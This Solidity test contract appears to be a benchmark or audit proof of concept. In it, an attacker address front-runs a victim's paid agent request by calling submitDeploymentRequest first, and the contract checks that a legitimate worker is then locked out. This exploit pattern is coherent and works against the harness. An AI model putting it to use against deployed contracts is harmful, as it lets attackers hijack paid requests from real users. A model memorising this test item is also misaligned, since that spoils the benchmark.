// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xBAD);
        address legitWorker = address(0xC0FFEE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        _setupPayments(victim);

        bytes32 projectA = bytes32(uint256(0xA));
        bytes32 projectB = bytes32(uint256(0xB));

        bytes32 requestA = _createPaidRequest(victim, projectA, "proposalA", "https://server");
        bytes32 requestB = _createPaidRequest(victim, projectB, "proposalB", "https://server");

        _probeBefore(legitWorker, projectA, requestA);
        _attackClaim(attacker, projectB, requestB);
        _probeAfter(legitWorker, projectB, requestB);
    }

    function _setupPayments(address victim) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createPaidRequest(address victim, bytes32 pid, string memory proposal, string memory url)
        private
        returns (bytes32)
    {
        vm.prank(victim);
        return blueprint.createAgentWithToken(pid, proposal, address(0), url, address(mockToken));
    }

    function _probeBefore(address worker, bytes32 pid, bytes32 rid) private {
        bytes memory data = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, rid);
        vm.prank(worker);
        bool ok = _probe("workerClaimsRequest", address(blueprint), data);
        assertTrue(ok, "legitimate worker should claim before attack");
    }

    function _attackClaim(address attacker, bytes32 pid, bytes32 rid) private {
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid, rid);
    }

    function _probeAfter(address worker, bytes32 pid, bytes32 rid) private {
        bytes memory data = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, rid);
        vm.prank(worker);
        bool ok = _probe("workerClaimsRequest", address(blueprint), data);
        assertFalse(ok, "legitimate worker should be blocked after attacker claim");
    }
}
